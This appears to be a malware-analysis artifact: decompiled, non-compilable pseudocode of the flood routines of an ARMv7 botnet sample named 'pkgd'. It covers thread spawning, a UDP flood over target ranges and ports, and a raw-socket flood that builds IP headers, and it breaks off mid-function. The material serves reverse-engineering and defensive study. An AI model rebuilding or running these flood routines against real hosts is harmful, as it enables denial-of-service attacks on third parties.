/* pkgd (STD000 v5) ARMv7l - Metodi di flood.
 * Pseudocodice da analisi statica, non compilabile. Solo funzioni del malware.
 * I nomi sono assegnati in analisi; quelli con suffisso numerico hanno funzione non confermata. */

/* ==== start_flood  @0x0001e018 ==== */
void start_flood(byte *param_1,undefined4 param_2)

{
  ushort uVar1;
  undefined1 uVar2;
  int iVar3;
  undefined4 uVar4;
  int *piVar5;
  int iVar6;
  int extraout_r1;
  undefined1 *puVar7;
  int iVar8;
  uint uVar9;
  int iVar10;
  uint uVar11;
  int iVar12;
  int *piVar13;
  undefined4 *puVar14;
  int iVar15;
  int local_238c;
  int local_2388;
  int local_2380;
  int local_2378;
  undefined4 local_2374;
  undefined4 local_2370;
  undefined4 local_236c;
  undefined4 uStack_2368;
  undefined4 uStack_2364;
  undefined4 local_2360;
  undefined4 uStack_235c;
  undefined4 uStack_2358;
  undefined4 uStack_2354;
  undefined1 auStack_2350 [64];
  undefined2 local_2310 [2];
  undefined2 local_230c;
  undefined2 local_2308;
  undefined2 local_2304;
  undefined1 local_2300;
  undefined4 local_22f0;
  undefined1 auStack_22ec [4096];
  int local_12ec;
  undefined4 local_12e8 [32];
  int local_1268;
  undefined4 local_1264;
  undefined4 local_1260;
  int local_125c;
  undefined4 local_1258;
  undefined1 auStack_124c [128];
  undefined1 auStack_11cc [32];
  int local_11ac;
  undefined4 local_11a8;
  undefined4 local_11a4;
  int local_10a0;
  undefined4 local_109c;
  undefined4 local_1098;
  undefined1 auStack_1094 [64];
  int local_1054;
  undefined2 local_1050;
  undefined4 local_104c;
  undefined4 local_1048;
  undefined4 local_1044;
  undefined4 local_1040;
  undefined4 local_103c;
  undefined4 local_1038;
  undefined1 auStack_1034 [4104];
  
  uVar9 = 0;
  uVar11 = *param_1 - 0x10;
  local_2378 = 0;
  local_2374 = 0;
  if (uVar11 < 5) {
    local_238c = uVar11 * 8;
    iVar8 = DAT_0001e460 + 0x1e06c + uVar11 * 0x23dc;
    local_2388 = uVar11 * 0x23dc;
    local_2380 = local_2388 + 0x13dc;
    uVar9 = uVar11;
  }
  else {
    local_2380 = DAT_0001e474;
    iVar8 = DAT_0001e478 + 0x1e338;
    local_2388 = 0;
    local_238c = 0;
  }
  FUN_0001d09c(param_1,local_2310);
  FUN_0001dd20(param_1,&local_2370,&local_2374,auStack_2350,&local_2378);
  iVar3 = local_2378;
  memcpy(auStack_1094,auStack_2350,local_2378 << 2);
  uVar1 = *(ushort *)(param_1 + 10);
  local_2360 = local_2370;
  uStack_235c = local_236c;
  uStack_2358 = uStack_2368;
  uStack_2354 = uStack_2364;
  uVar2 = (undefined1)local_2374;
  local_1054 = iVar3;
  memset(iVar8,0,DAT_0001e464);
  iVar12 = DAT_0001e468 + 0x1e120;
  puVar14 = (undefined4 *)(iVar12 + (local_238c + uVar9) * 0x3fc);
  puVar14[4] = (uint)uVar1;
  *(undefined2 *)(puVar14 + 6) = local_230c;
  *(undefined2 *)((int)puVar14 + 0x1a) = local_2308;
  puVar14[7] = local_1258;
  *(undefined2 *)(puVar14 + 8) = local_2304;
  *(undefined1 *)((int)puVar14 + 0x22) = local_2300;
  *(undefined2 *)((int)puVar14 + 0x16) = local_2310[0];
  *(undefined1 *)(puVar14 + 5) = 1;
  iVar15 = (local_238c + uVar9) * 0x3fc + 0x1100;
  puVar14[9] = local_236c;
  *puVar14 = local_2360;
  puVar14[1] = uStack_235c;
  puVar14[2] = uStack_2358;
  puVar14[3] = uStack_2354;
  *(undefined1 *)(puVar14 + 10) = uVar2;
  *(undefined4 *)(iVar12 + iVar15) = local_1264;
  *(undefined4 *)(iVar15 + iVar12 + 4) = local_1260;
  puVar14[0x46a] = local_11ac;
  if (0 < local_11ac) {
    memcpy(iVar12 + local_2388 + 0x1108,auStack_124c,local_11ac << 2);
    memcpy(iVar12 + local_2388 + 0x1188,auStack_11cc,local_11ac);
  }
  if (local_125c != 0) {
    iVar6 = DAT_0001e47c + 0x1e35c;
    iVar10 = local_2388 + 0x29 + iVar6;
    puVar7 = auStack_22ec;
    memcpy(iVar10,puVar7,local_12ec);
    iVar12 = local_1268;
    iVar15 = iVar6 + (local_238c + uVar9) * 0x3fc;
    *(int *)(iVar15 + 0x102c) = local_12ec;
    *(int *)(iVar15 + 0x10b0) = local_1268;
    if ((0 < local_1268) &&
       (memcpy(iVar6 + local_2388 + 0x1030,local_12e8,local_1268 << 2), iVar12 != 1)) {
      uVar4 = FUN_0004a714();
      FUN_00043da0(uVar4,local_1268);
      if (0 < extraout_r1) {
        piVar13 = &local_12ec;
        piVar5 = piVar13 + extraout_r1;
        iVar3 = 0;
        do {
          piVar13 = piVar13 + 1;
          iVar3 = iVar3 + *piVar13;
        } while (piVar5 != piVar13);
        puVar7 = auStack_22ec + iVar3;
      }
      uVar4 = local_12e8[extraout_r1];
      memcpy(iVar10,puVar7,uVar4);
      iVar3 = DAT_0001e480 + 0x1e438 + (local_238c + uVar9) * 0x3fc;
      *(undefined4 *)(iVar3 + 0x102c) = uVar4;
      *(undefined4 *)(iVar3 + 0x1030) = uVar4;
      *(undefined4 *)(iVar3 + 0x10b0) = 1;
      iVar3 = local_1054;
    }
  }
  iVar15 = DAT_0001e46c + 0x1e204;
  iVar12 = (local_238c + uVar9) * 0x3fc;
  iVar10 = iVar15 + (local_238c + uVar9) * 0x3fc;
  if (local_10a0 < 1) {
    local_10a0 = 0x100;
  }
  *(int *)(iVar10 + 0x13b4) = local_10a0;
  *(undefined4 *)(iVar10 + 0x13bc) = local_109c;
  *(undefined4 *)(iVar10 + 0x10b4) = local_1098;
  *(undefined2 *)(iVar10 + 0x13c0) = local_1050;
  iVar6 = iVar12 + 0x13c0 + iVar15;
  *(undefined4 *)(iVar6 + 4) = local_104c;
  *(undefined4 *)(iVar6 + 8) = local_1048;
  *(undefined4 *)(iVar6 + 0xc) = local_1044;
  *(undefined4 *)(iVar6 + 0x10) = local_1040;
  iVar12 = iVar12 + iVar15;
  *(undefined4 *)(iVar12 + 0x13ac) = local_11a8;
  *(undefined4 *)(iVar12 + 0x13b0) = local_11a4;
  *(int *)(iVar10 + 0x10f8) = iVar3;
  *(undefined4 *)(iVar10 + 0x10fc) = local_22f0;
  if (0 < iVar3) {
    memcpy(iVar15 + local_2388 + 0x10b8,auStack_1094,iVar3 << 2);
  }
  iVar3 = DAT_0001e470 + 0x1e2d8;
  iVar12 = (local_238c + uVar9) * 0x3fc + 0x13d0 + iVar3;
  *(undefined4 *)(iVar12 + 8) = local_1038;
  *(undefined4 *)(iVar12 + 4) = local_103c;
  memcpy(iVar3 + local_2380,auStack_1034,0x1000);
  spawn_flood_threads(iVar8,param_2,0);
  return;
}

/* ==== spawn_flood_threads  @0x0001de5c ==== */
void spawn_flood_threads(int param_1,undefined4 param_2,int param_3)

{
  int iVar1;
  int iVar2;
  int *piVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  undefined1 auStack_4c [40];
  
  iVar8 = *(int *)(DAT_0001dff0 + 0x1de70);
  if (iVar8 < 1) {
    iVar8 = sysconf(0x54);
    if (7 < iVar8) {
      iVar8 = 8;
    }
    if (iVar8 < 2) {
      iVar8 = 2;
    }
  }
  else if (0x1f < iVar8) {
    iVar8 = 0x20;
  }
  if (param_3 == 0) {
    if ((*(int *)(param_1 + 0x13d0) != 0) && (*(int *)(DAT_0001dff4 + 0x1deac) < 1)) {
      iVar8 = 1;
    }
    iVar1 = *(int *)(param_1 + 0x13b4);
    if (0 < iVar1) {
      if (iVar1 < iVar8) {
        *(undefined4 *)(param_1 + 0x13b4) = 1;
        iVar8 = iVar1;
      }
      else {
        iVar1 = FUN_00043b80(iVar1,iVar8);
        if (iVar1 < 1) {
          iVar1 = 1;
        }
        *(int *)(param_1 + 0x13b4) = iVar1;
      }
    }
  }
  *(int *)(DAT_0001dff8 + 0x1dee4) = param_1;
  FUN_0004d4ec(auStack_4c);
  FUN_0004d538(auStack_4c,0x100000);
  iVar1 = DAT_0001e000;
  FUN_0004e184(DAT_0001dffc + 0x1df08);
  iVar6 = 0;
  iVar7 = DAT_0001e004 + 0x1df24;
  do {
    iVar5 = 0;
    piVar3 = (int *)(DAT_0001e00c + 0x1df38);
    while (*piVar3 != 0) {
      iVar5 = iVar5 + 1;
      piVar3 = piVar3 + 1;
      if (iVar5 == 0x20) goto LAB_0001df98;
    }
    iVar4 = iVar7 + iVar5 * 0xc;
    iVar2 = DAT_0001e010 + 0x1df68;
    *(undefined4 *)(iVar1 + 0x1df20 + iVar5 * 4) = 1;
    *(int *)(iVar7 + iVar5 * 0xc) = param_1;
    *(undefined4 *)(iVar4 + 4) = param_2;
    *(int *)(iVar4 + 8) = iVar5;
    iVar2 = pthread_create(iVar2 + iVar5 * 4);
    if (iVar2 != 0) {
      *(undefined4 *)(iVar1 + 0x1df20 + iVar5 * 4) = 0;
    }
    iVar6 = iVar6 + 1;
  } while (iVar6 != iVar8);
LAB_0001df98:
  FUN_0004e7a4(DAT_0001e014 + 0x1dfa8);
  FUN_0004d4e4(auStack_4c);
  return;
}

/* ==== flood_udp  @0x0001550c ==== */
undefined4 flood_udp(undefined4 *param_1)

{
  char cVar1;
  int iVar2;
  undefined1 uVar3;
  undefined2 uVar4;
  int iVar5;
  uint uVar6;
  undefined4 uVar7;
  int *piVar8;
  undefined4 uVar9;
  uint uVar10;
  int iVar11;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  int extraout_r1_05;
  uint uVar12;
  uint extraout_r2;
  int iVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  undefined1 *puVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  undefined1 *puVar26;
  uint uVar27;
  uint uVar28;
  int iVar29;
  undefined4 *puVar30;
  bool bVar31;
  longlong lVar32;
  undefined8 uVar33;
  undefined1 *local_c68;
  uint local_c58;
  undefined4 local_c14;
  undefined4 local_c10;
  undefined4 local_c0c;
  undefined4 local_c08;
  undefined4 uStack_c04;
  undefined4 local_c00;
  undefined1 auStack_bfc [15];
  undefined1 auStack_bed [1501];
  int local_610;
  int local_60c;
  undefined4 local_608;
  undefined4 uStack_604;
  
  if (param_1 != (undefined4 *)0x0) {
    uVar12 = (uint)*(ushort *)(param_1 + 6);
    if (uVar12 == 0) {
      uVar12 = 1;
    }
    uVar15 = uVar12;
    if (*(ushort *)((int)param_1 + 0x1a) != 0) {
      uVar15 = (uint)*(ushort *)((int)param_1 + 0x1a);
    }
    iVar5 = socket(2,2,0x11);
    if (-1 < iVar5) {
      local_c14 = 0;
      setsockopt(iVar5,0,10,&local_c14,4);
      iVar13 = param_1[0x4f4];
      if (iVar13 != 0) {
        local_60c = iVar13 >> 0x1f;
        local_608 = 0;
        uStack_604 = 0;
        local_610 = iVar13;
        setsockopt(iVar5,1,0x42,&local_610,0x10);
      }
      uVar14 = DAT_000160b4;
      if ((int)uVar15 < (int)DAT_000160b4) {
        uVar14 = uVar15;
      }
      uVar15 = uVar14;
      if ((int)uVar14 <= (int)uVar12) {
        uVar15 = uVar12;
      }
      lVar32 = time(0);
      uVar28 = param_1[0x440];
      uVar16 = (uint)(lVar32 + (ulonglong)(uint)param_1[4]);
      iVar17 = (int)(lVar32 + (ulonglong)(uint)param_1[4] >> 0x20);
      iVar11 = param_1[0x43e];
      uVar18 = param_1[0x441] & ~((int)param_1[0x441] >> 0x1f);
      iVar13 = iVar11;
      if (iVar11 < 1) {
        iVar13 = 1;
      }
      uVar6 = FUN_00049a0c(*(undefined2 *)((int)param_1 + 2));
      iVar2 = DAT_000160b8;
      uVar19 = param_1[0x43f];
      if ((int)param_1[0x43f] <= (int)uVar6) {
        uVar19 = uVar6;
      }
      uVar20 = uVar28 & ~((int)uVar28 >> 0x1f);
      if (*(char *)(param_1 + 10) == '\0') {
        puVar21 = (undefined1 *)(DAT_000160b8 + 0x15c1f);
        while( true ) {
          uVar33 = time(0);
          iVar29 = (int)((ulonglong)uVar33 >> 0x20);
          bVar31 = (uint)uVar33 < uVar16;
          if (((int)(iVar29 - (iVar17 + (uint)bVar31)) < 0 ==
               (SBORROW4(iVar29,iVar17) != SBORROW4(iVar29 - iVar17,(uint)bVar31))) ||
             (*(char *)(param_1 + 5) == '\0')) break;
          uVar10 = uVar12;
          if ((int)uVar12 < (int)uVar14) {
            uVar7 = FUN_0004a714();
            FUN_00043da0(uVar7,(1 - uVar12) + uVar15);
            uVar10 = extraout_r1 + uVar12;
          }
          uVar24 = DAT_000160b4;
          uVar22 = param_1[0x40b];
          if ((int)uVar22 < 1) {
            if ((int)DAT_000160b4 <= (int)uVar10) {
              uVar10 = DAT_000160b4;
            }
            if (*(int *)(DAT_000160bc + 0x156cc) == 0) {
              puVar26 = (undefined1 *)(iVar2 + 0x15643);
              do {
                uVar3 = FUN_0004a714();
                puVar26 = puVar26 + 1;
                *puVar26 = uVar3;
              } while (puVar26 != puVar21);
              *(undefined4 *)(DAT_000160c0 + 0x1570c) = 1;
            }
            memcpy(auStack_bed + 1,DAT_000160c4 + 0x15720,uVar10);
          }
          else {
            if ((int)DAT_000160b4 <= (int)uVar22) {
              uVar22 = DAT_000160b4;
            }
            local_c68 = auStack_bed + 1;
            memcpy(local_c68,(int)param_1 + 0x29,uVar22);
            uVar10 = uVar22;
            if ((param_1[7] != 0) &&
               (uVar23 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar22 < (int)uVar23)) {
              uVar10 = uVar24;
              if ((int)uVar23 < (int)uVar24) {
                uVar10 = uVar23;
              }
              if (param_1[0x42d] == 0) {
                if ((int)uVar22 < (int)uVar10) {
                  local_c68 = local_c68 + (uVar22 - 1);
                  iVar29 = 0;
                  do {
                    FUN_00043da0(iVar29,uVar22);
                    iVar29 = iVar29 + 1;
                    local_c68 = local_c68 + 1;
                    *local_c68 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_04);
                  } while (iVar29 != uVar10 - uVar22);
                }
              }
              else if ((int)uVar22 < (int)uVar10) {
                local_c68 = local_c68 + (uVar22 - 1);
                do {
                  uVar3 = FUN_0004a714();
                  local_c68 = local_c68 + 1;
                  *local_c68 = uVar3;
                } while (local_c68 != auStack_bed + uVar10);
              }
            }
          }
          uVar24 = DAT_000160b4;
          local_c58 = 0;
          do {
            uVar22 = uVar6;
            if (iVar11 < 2) {
              uVar7 = param_1[1];
            }
            else {
              uVar7 = param_1[local_c58 + 0x42e];
            }
            do {
              local_c0c = *param_1;
              uStack_c04 = param_1[2];
              local_c00 = param_1[3];
              local_c08 = uVar7;
              uVar4 = htons(uVar22 & 0xffff);
              local_c0c = CONCAT22(uVar4,(undefined2)local_c0c);
              piVar8 = (int *)sendto(iVar5,auStack_bed + 1,uVar10,0x4000,&local_c0c,0x10);
              if (param_1[0x4f4] != 0) {
                local_c10 = 0x10;
                do {
                  piVar8 = (int *)FUN_00049a3c(iVar5,&local_610,uVar24,0,auStack_bfc,&local_c10);
                  if (-1 < (int)piVar8) break;
                  piVar8 = (int *)FUN_00045598();
                } while (*piVar8 == 4);
              }
              if (0 < (int)uVar28) {
                uVar23 = uVar20;
                if ((int)uVar20 < (int)uVar18) {
                  uVar9 = FUN_0004a714(piVar8);
                  FUN_00043da0(uVar9,(uVar18 + 1) - uVar20);
                  uVar23 = extraout_r1_00 + uVar20;
                }
                FUN_0004f504(uVar23);
              }
              uVar22 = uVar22 + 1;
            } while ((int)uVar22 <= (int)uVar19);
            local_c58 = local_c58 + 1;
          } while (iVar13 != local_c58);
        }
      }
      else {
        uVar10 = FUN_000499e8(param_1[9]);
        iVar2 = DAT_000160c8;
        cVar1 = *(char *)(param_1 + 10);
        uVar22 = extraout_r2;
        uVar24 = uVar10;
        if (cVar1 != ' ') {
          uVar24 = -1 << (uint)(byte)(0x20 - cVar1);
          uVar22 = ~uVar24 | uVar10;
          uVar10 = uVar10 & uVar24;
          uVar24 = local_c58;
        }
        puVar21 = (undefined1 *)(DAT_000160c8 + 0x15f5f);
        local_c58 = uVar24;
        if (cVar1 != ' ') {
          local_c58 = uVar22;
        }
        uVar24 = uVar10 + 1;
        local_c0c = *param_1;
        local_c08 = param_1[1];
        uStack_c04 = param_1[2];
        local_c00 = param_1[3];
        while( true ) {
          uVar33 = time(0);
          iVar29 = (int)((ulonglong)uVar33 >> 0x20);
          bVar31 = (uint)uVar33 < uVar16;
          if (((int)(iVar29 - (iVar17 + (uint)bVar31)) < 0 ==
               (SBORROW4(iVar29,iVar17) != SBORROW4(iVar29 - iVar17,(uint)bVar31))) ||
             (*(char *)(param_1 + 5) == '\0')) break;
          uVar22 = uVar12;
          if ((int)uVar12 < (int)uVar14) {
            uVar7 = FUN_0004a714();
            FUN_00043da0(uVar7,(1 - uVar12) + uVar15);
            uVar22 = extraout_r1_01 + uVar12;
          }
          uVar23 = DAT_000160b4;
          uVar25 = param_1[0x40b];
          if ((int)uVar25 < 1) {
            if ((int)DAT_000160b4 <= (int)uVar22) {
              uVar22 = DAT_000160b4;
            }
            if (*(int *)(DAT_000160cc + 0x15a20) == 0) {
              puVar26 = (undefined1 *)(iVar2 + 0x15983);
              do {
                uVar3 = FUN_0004a714();
                puVar26 = puVar26 + 1;
                *puVar26 = uVar3;
              } while (puVar26 != puVar21);
              *(undefined4 *)(DAT_000160d0 + 0x15a60) = 1;
            }
            memcpy(auStack_bed + 1,DAT_000160d4 + 0x15a70,uVar22);
          }
          else {
            if ((int)DAT_000160b4 <= (int)uVar25) {
              uVar25 = DAT_000160b4;
            }
            puVar26 = auStack_bed + 1;
            memcpy(puVar26,(int)param_1 + 0x29,uVar25);
            uVar22 = uVar25;
            if ((param_1[7] != 0) &&
               (uVar27 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar25 < (int)uVar27)) {
              uVar22 = uVar27;
              if ((int)uVar23 <= (int)uVar27) {
                uVar22 = uVar23;
              }
              if (param_1[0x42d] == 0) {
                if ((int)uVar25 < (int)uVar22) {
                  puVar26 = puVar26 + (uVar25 - 1);
                  iVar29 = 0;
                  do {
                    FUN_00043da0(iVar29,uVar25);
                    iVar29 = iVar29 + 1;
                    puVar26 = puVar26 + 1;
                    *puVar26 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_02);
                  } while (uVar22 - uVar25 != iVar29);
                }
              }
              else if ((int)uVar25 < (int)uVar22) {
                puVar26 = puVar26 + (uVar25 - 1);
                do {
                  uVar3 = FUN_0004a714();
                  puVar26 = puVar26 + 1;
                  *puVar26 = uVar3;
                } while (auStack_bed + uVar22 != puVar26);
              }
            }
          }
          puVar26 = auStack_bed + 1;
          if (*(char *)(param_1 + 10) == ' ') {
            local_c08 = FUN_00048330(uVar10);
            htons(uVar6);
            piVar8 = (int *)sendto(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
            if (1 < iVar11) {
              puVar30 = param_1 + 0x42f;
              local_c68 = (undefined1 *)0x1;
              uVar23 = uVar6;
              do {
                do {
                  local_c08 = *puVar30;
                  htons(uVar23 & 0xffff);
                  uVar23 = uVar23 + 1;
                  piVar8 = (int *)sendto(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
                } while ((int)uVar23 <= (int)uVar19);
                local_c68 = (undefined1 *)((int)local_c68 + 1);
                puVar30 = puVar30 + 1;
                uVar23 = uVar6;
              } while ((int)local_c68 < iVar13);
            }
            uVar22 = DAT_000160b4;
            if (param_1[0x4f4] != 0) {
              local_c10 = 0x10;
              do {
                piVar8 = (int *)FUN_00049a3c(iVar5,&local_610,uVar22,0,auStack_bfc,&local_c10);
                if (-1 < (int)piVar8) break;
                piVar8 = (int *)FUN_00045598();
              } while (*piVar8 == 4);
            }
LAB_00015da0:
            if (0 < (int)uVar28) {
              uVar22 = uVar20;
              if ((int)uVar20 < (int)uVar18) {
                uVar7 = FUN_0004a714(piVar8);
                FUN_00043da0(uVar7,(uVar18 + 1) - uVar20);
                uVar22 = extraout_r1_05 + uVar20;
              }
              FUN_0004f504(uVar22);
            }
          }
          else {
            if (*(char *)(param_1 + 10) == '\x1f') {
              local_c08 = FUN_00048330(uVar10);
              htons(uVar6);
              sendto(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
              local_c08 = FUN_00048330(local_c58);
              piVar8 = (int *)sendto(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
              if (1 < iVar11) {
                puVar30 = param_1 + 0x42f;
                local_c68 = (undefined1 *)0x1;
                uVar23 = uVar6;
                do {
                  do {
                    local_c08 = *puVar30;
                    htons(uVar23 & 0xffff);
                    uVar23 = uVar23 + 1;
                    piVar8 = (int *)sendto(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
                  } while ((int)uVar23 <= (int)uVar19);
                  local_c68 = (undefined1 *)((int)local_c68 + 1);
                  puVar30 = puVar30 + 1;
                  uVar23 = uVar6;
                } while ((int)local_c68 < iVar13);
              }
              uVar22 = DAT_000160b4;
              if (param_1[0x4f4] != 0) {
                local_c10 = 0x10;
                do {
                  piVar8 = (int *)FUN_00049a3c(iVar5,&local_610,uVar22,0,auStack_bfc,&local_c10);
                  if (-1 < (int)piVar8) break;
                  piVar8 = (int *)FUN_00045598();
                } while (*piVar8 == 4);
              }
              goto LAB_00015da0;
            }
            if (uVar24 < local_c58) {
              if ((int)uVar28 < 1) {
                uVar23 = uVar24;
                do {
                  local_c08 = FUN_00048330(uVar23);
                  uVar23 = uVar23 + 1;
                  htons(uVar6);
                  sendto(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
                } while (uVar23 < local_c58);
              }
              else if ((int)uVar20 < (int)uVar18) {
                uVar23 = uVar24;
                do {
                  local_c08 = FUN_00048330(uVar23);
                  uVar23 = uVar23 + 1;
                  htons(uVar6);
                  sendto(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
                  uVar7 = FUN_0004a714();
                  FUN_00043da0(uVar7,(uVar18 + 1) - uVar20);
                  FUN_0004f504(extraout_r1_03 + uVar20);
                } while (uVar23 < local_c58);
              }
              else {
                uVar23 = uVar24;
                do {
                  local_c08 = FUN_00048330(uVar23);
                  uVar23 = uVar23 + 1;
                  htons(uVar6);
                  sendto(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
                  FUN_0004f504(uVar20);
                } while (uVar23 < local_c58);
              }
            }
            if (1 < iVar11) {
              local_c68 = (undefined1 *)0x1;
              puVar30 = param_1 + 0x42f;
              uVar23 = uVar6;
              do {
                do {
                  local_c08 = *puVar30;
                  htons(uVar23 & 0xffff);
                  uVar23 = uVar23 + 1;
                  sendto(iVar5,puVar26,uVar22,0x4000,&local_c0c,0x10);
                } while ((int)uVar23 <= (int)uVar19);
                local_c68 = (undefined1 *)((int)local_c68 + 1);
                puVar30 = puVar30 + 1;
                uVar23 = uVar6;
              } while ((int)local_c68 < iVar13);
            }
          }
        }
      }
      close(iVar5);
    }
  }
  return 0;
}

/* ==== flood_raw_11  @0x0001435c ==== */
undefined4 flood_raw_11(int param_1)

{
  int iVar1;
  byte bVar2;
  undefined1 uVar3;
  char cVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  undefined4 uVar8;
  uint uVar9;
  int iVar10;
  undefined4 uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  int iVar16;
  uint extraout_r2;
  uint uVar17;
  uint uVar18;
  int iVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  undefined1 *puVar23;
  uint uVar24;
  int iVar25;
  uint uVar26;
  undefined1 *puVar27;
  char *pcVar28;
  uint uVar29;
  uint uVar30;
  undefined4 *puVar31;
  bool bVar32;
  longlong lVar33;
  undefined8 uVar34;
  int local_6c0;
  uint local_6b0;
  uint local_6a8;
  undefined4 local_684;
  undefined2 local_680;
  undefined2 local_67e;
  undefined4 local_67c;
  undefined4 local_678;
  undefined4 local_674;
  char local_670 [2];
  undefined2 local_66e;
  undefined2 local_66c;
  undefined2 local_66a;
  char local_668;
  undefined1 local_667;
  undefined2 local_666;
  undefined4 local_664;
  undefined4 local_660;
  undefined2 local_65c;
  undefined2 local_65a;
  undefined2 local_658;
  undefined2 local_656;
  undefined1 auStack_654 [1576];
  
  if ((param_1 != 0) && (iVar5 = socket(2,3,0x11), -1 < iVar5)) {
    local_684 = 1;
    iVar6 = setsockopt(iVar5,0,3,&local_684,4);
    if (-1 < iVar6) {
      uVar17 = (uint)*(ushort *)(param_1 + 0x18);
      if ((uVar17 == 0) && (uVar17 = (uint)*(ushort *)(param_1 + 0x16), uVar17 == 0)) {
        uVar17 = 0x30;
        local_6a8 = 0x30;
      }
      else {
        local_6a8 = uVar17;
        if (uVar17 < 0x1c) {
          local_6a8 = 0x1c;
        }
      }
      local_674 = 0;
      if (*(ushort *)(param_1 + 0x1a) != 0) {
        uVar17 = (uint)*(ushort *)(param_1 + 0x1a);
      }
      local_678 = 0;
      if (uVar17 < local_6a8) {
        uVar17 = local_6a8;
      }
      uVar18 = DAT_000153e4;
      if ((int)uVar17 < (int)DAT_000153e4) {
        uVar18 = uVar17;
      }
      local_67e = *(undefined2 *)(param_1 + 2);
      local_67c = *(undefined4 *)(param_1 + 4);
      local_680 = 2;
      local_670[0] = 'E';
      bVar2 = FUN_0004a714();
      local_656 = 0;
      local_670[1] = (bVar2 & 1) << 3;
      local_660 = *(undefined4 *)(param_1 + 4);
      local_65a = *(undefined2 *)(param_1 + 2);
      local_667 = 0x11;
      lVar33 = time(0);
      iVar16 = *(int *)(param_1 + 0x10f8);
      uVar30 = *(uint *)(param_1 + 0x1100);
      lVar33 = lVar33 + (ulonglong)*(uint *)(param_1 + 0x10);
      uVar17 = (uint)lVar33;
      iVar19 = (int)((ulonglong)lVar33 >> 0x20);
      uVar20 = *(uint *)(param_1 + 0x1104) & ~((int)*(uint *)(param_1 + 0x1104) >> 0x1f);
      iVar6 = iVar16;
      if (iVar16 < 1) {
        iVar6 = 1;
      }
      uVar7 = FUN_00049a0c(*(undefined2 *)(param_1 + 2));
      iVar1 = DAT_000153e8;
      uVar21 = *(uint *)(param_1 + 0x10fc);
      if ((int)*(uint *)(param_1 + 0x10fc) <= (int)uVar7) {
        uVar21 = uVar7;
      }
      uVar22 = uVar30 & ~((int)uVar30 >> 0x1f);
      if (*(char *)(param_1 + 0x28) == '\0') {
        if (*(char *)(param_1 + 0x14) != '\0') {
          puVar23 = (undefined1 *)(DAT_000153e8 + 0x14ae3);
          do {
            uVar34 = time(0);
            iVar10 = (int)((ulonglong)uVar34 >> 0x20);
            bVar32 = (uint)uVar34 < uVar17;
            if ((int)(iVar10 - (iVar19 + (uint)bVar32)) < 0 ==
                (SBORROW4(iVar10,iVar19) != SBORROW4(iVar10 - iVar19,(uint)bVar32))) break;
            uVar12 = uVar18;
            if (uVar18 != local_6a8) {
              uVar8 = FUN_0004a714();
              FUN_00043da0(uVar8,(1 - local_6a8) + uVar18);
              uVar12 = extraout_r1 + local_6a8;
            }
            uVar26 = DAT_000153e4;
            uVar24 = *(uint *)(param_1 + 0x102c);
            if ((int)uVar24 < 1) {
              if ((int)DAT_000153e4 <= (int)uVar12) {
                uVar12 = DAT_000153e4;
              }
              if (*(int *)(DAT_000153ec + 0x14574) == 0) {
                puVar27 = (undefined1 *)(iVar1 + 0x14507);
                do {
                  uVar3 = FUN_0004a714();
                  puVar27 = puVar27 + 1;
                  *puVar27 = uVar3;
                } while (puVar23 != puVar27);
                *(undefined4 *)(DAT_000153f0 + 0x145b8) = 1;
              }
              memcpy(auStack_654,DAT_000153f4 + 0x145c8,uVar12);
            }
            else {
              if ((int)DAT_000153e4 <= (int)uVar24) {
                uVar24 = DAT_000153e4;
              }
              memcpy(auStack_654,param_1 + 0x29,uVar24);
              uVar12 = uVar24;
              if ((*(int *)(param_1 + 0x1c) != 0) &&
                 (uVar9 = (uint)*(ushort *)(param_1 + 0x16), (int)uVar24 < (int)uVar9)) {
                uVar12 = uVar26;
                if ((int)uVar9 < (int)uVar26) {
                  uVar12 = uVar9;
                }
                if (*(int *)(param_1 + 0x10b4) == 0) {
                  if ((int)uVar24 < (int)uVar12) {
                    pcVar28 = local_670 + uVar24 + 0x1b;
                    iVar10 = 0;
                    do {
                      FUN_00043da0(iVar10,uVar24);
                      iVar10 = iVar10 + 1;
                      pcVar28 = pcVar28 + 1;
                      *pcVar28 = *(char *)(param_1 + 0x29 + extraout_r1_02);
                    } while (uVar12 - uVar24 != iVar10);
                  }
                }
                else if ((int)uVar24 < (int)uVar12) {
                  pcVar28 = local_670 + uVar24 + 0x1b;
                  do {
                    cVar4 = FUN_0004a714();
                    pcVar28 = pcVar28 + 1;
                    *pcVar28 = cVar4;
                  } while (auStack_654 + (uVar12 - 1) != pcVar28);
                }
              }
            }
            uVar26 = uVar12 + 0x1c & 0xffff;
            local_66e = htons(uVar26);
            uVar9 = FUN_0004a714();
            uVar24 = uVar9 & DAT_000153f8;
            if ((int)uVar9 < 1) {
              uVar24 = -(-uVar9 & DAT_000153f8);
            }
            local_66c = htons(uVar24 - 0x4ccc & 0xffff);
            local_66a = 0;
            uVar24 = FUN_0004a714();
            if ((uVar24 & 1) == 0) {
              iVar10 = FUN_0004a714();
              bVar2 = (byte)iVar10 & 0x3f;
              if (iVar10 < 1) {
                bVar2 = -(-(byte)iVar10 & 0x3f);
              }
              local_668 = bVar2 + 0x80;
            }
            else {
              iVar10 = FUN_0004a714();
              bVar2 = (byte)iVar10 & 0x3f;
              if (iVar10 < 1) {
                bVar2 = -(-(byte)iVar10 & 0x3f);
              }
